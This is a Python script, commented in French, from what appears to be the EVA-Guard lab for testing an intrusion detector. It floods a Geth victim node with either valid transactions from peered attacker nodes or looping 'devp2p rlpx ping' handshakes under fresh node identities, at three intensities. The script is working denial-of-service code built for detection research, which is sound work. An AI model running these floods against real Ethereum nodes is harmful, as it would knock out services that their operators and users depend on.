"""
DoS par flooding P2P (labo uniquement) — la victime est surchargée de messages P2P.

Deux variantes :
  - dos_tx   : flood de TRANSACTIONS. Les attaquants (comptes pré-financés et déverrouillés)
               créent beaucoup de transactions valides. Elles arrivent à la victime par P2P :
               txpool pleine, CPU et trafic P2P en hausse.
  - dos_conn : flood de CONNEXIONS. Un conteneur sur attack_net lance en boucle
               « devp2p rlpx ping » (outil officiel de Geth) : chaque ping = une nouvelle connexion
               avec un handshake RLPx chiffré complet, et une nouvelle identité de nœud (Sybil).

3 intensités : faible (dure à détecter -> bon test du Recall), moyenne, forte.

Usage direct :
    python attacks/dos_p2p/dos.py dos_tx --intensity forte --duration 60
"""

import argparse
import asyncio
import json
import random
import subprocess
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import lab  # noqa: E402

# intensité -> (nombre d'attaquants, transactions/s au total)
TX_LEVELS = {"faible": (2, 30), "moyenne": (4, 150), "forte": (6, 500)}
# intensité -> nombre de boucles de connexion en parallèle
CONN_LEVELS = {"faible": 2, "moyenne": 8, "forte": 24}
ALLTOOLS_IMAGE = "ethereum/client-go:alltools-v1.13.15"
FLOOD_CONTAINER = "eva-connflood"

_process = None


def rpc_url(i):
    return f"http://127.0.0.1:{28500 + i}"


# ------------------------------------------------------------ boucles d'attaque (sous-processus)


async def tx_flood(n, rate):
    import aiohttp

    attackers = json.loads((lab.CONFIG / "accounts.json").read_text(encoding="utf-8"))["attackers"]
    per_attacker = rate / n
    tick = 0.2

    async def one(session, i):
        sender = attackers[i - 1]
        credit = 0.0
        while True:
            credit += per_attacker * tick
            k, credit = int(credit), credit - int(credit)
            if k:
                batch = [{"jsonrpc": "2.0", "id": j, "method": "eth_sendTransaction", "params": [{
                    "from": sender, "to": "0x" + "%040x" % random.getrandbits(160), "value": "0x1",
                    "gas": "0x5208", "maxFeePerGas": hex(3 * 10**9), "maxPriorityFeePerGas": hex(10**9)}]}
                    for j in range(k)]
                try:
                    async with session.post(rpc_url(i), json=batch) as r:
                        await r.read()
                except Exception:
                    pass
            await asyncio.sleep(tick)

    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as session:
        await asyncio.gather(*(one(session, i) for i in range(1, n + 1)))


def start_conn_flood(loops):
    """Conteneur jetable sur attack_net : `loops` boucles de « devp2p rlpx ping » vers la victime."""
    loop = f"while :; do devp2p rlpx ping {lab.victim_enode()} >/dev/null 2>&1; done"
    script = f"for i in $(seq {loops}); do ({loop}) & done; wait"
    lab.run("docker", "run", "-d", "--rm", "--name", FLOOD_CONTAINER, "--network", "eva_attack_net",
            "--ip", "172.29.0.50", "--entrypoint", "/bin/sh", ALLTOOLS_IMAGE, "-c", script)


# ------------------------------------------------------------ start / stop (lanceur d'expériences)


def _start_attackers(n):
    names = [f"attacker{i}" for i in range(1, n + 1)]
    lab.compose("up", "-d", *names)
    for name in names:
        lab.wait_geth(f"eva-{name}")
    return names


def _start(variant, intensity):
    global _process
    levels = TX_LEVELS if variant == "dos_tx" else CONN_LEVELS
    intensity = intensity if intensity in levels else "moyenne"
    if variant == "dos_conn":
        print(f"[dos] dos_conn intensité {intensity} : {levels[intensity]} boucles de handshakes RLPx")
        start_conn_flood(levels[intensity])
        return
    n, rate = levels[intensity]
    print(f"[dos] dos_tx intensité {intensity} : {n} attaquants, ~{rate} tx/s")
    _start_attackers(n)
    enode = lab.victim_enode()
    for i in range(1, n + 1):  # les attaquants doivent être pairs de la victime pour lui envoyer les tx
        lab.geth(f"eva-attacker{i}", f'admin.addPeer("{enode}")')
    time.sleep(5)
    _process = subprocess.Popen([str(lab.PYTHON), __file__, variant, "--intensity", intensity, "--loop-only"],
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def _stop(**_):
    global _process
    print("[dos] arrêt : fin du flood, attaquants supprimés")
    if _process:
        _process.terminate()
        try:
            _process.wait(timeout=10)
        except subprocess.TimeoutExpired:
            _process.kill()
        _process = None
    lab.run("docker", "rm", "-f", FLOOD_CONTAINER, check=False)
    lab.compose("rm", "-sf", *[f"attacker{i}" for i in range(1, 11)], check=False)


SCENARIOS = {
    "dos_tx": (lambda intensity="moyenne", **_: _start("dos_tx", intensity), _stop),
    "dos_conn": (lambda intensity="moyenne", **_: _start("dos_conn", intensity), _stop),
}

# Après un flood de transactions, la victime garde des milliers de tx en attente
# (les autres nœuds ne les ont pas). On la redémarre pour vider sa txpool avant le run suivant.
CLEANUP = {"dos_tx": lab.reset_victim}


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DoS par flooding P2P (labo EVA-Guard uniquement)")
    parser.add_argument("variant", choices=["dos_tx", "dos_conn"])
    parser.add_argument("--intensity", default="moyenne", choices=["faible", "moyenne", "forte"])
    parser.add_argument("--duration", type=float, default=60)
    parser.add_argument("--loop-only", action="store_true", help="(interne) seulement la boucle de flood")
    args = parser.parse_args()
    if args.loop_only:
        asyncio.run(tx_flood(*TX_LEVELS[args.intensity]))
    else:
        try:
            _start(args.variant, args.intensity)
            time.sleep(args.duration)
        finally:
            _stop()
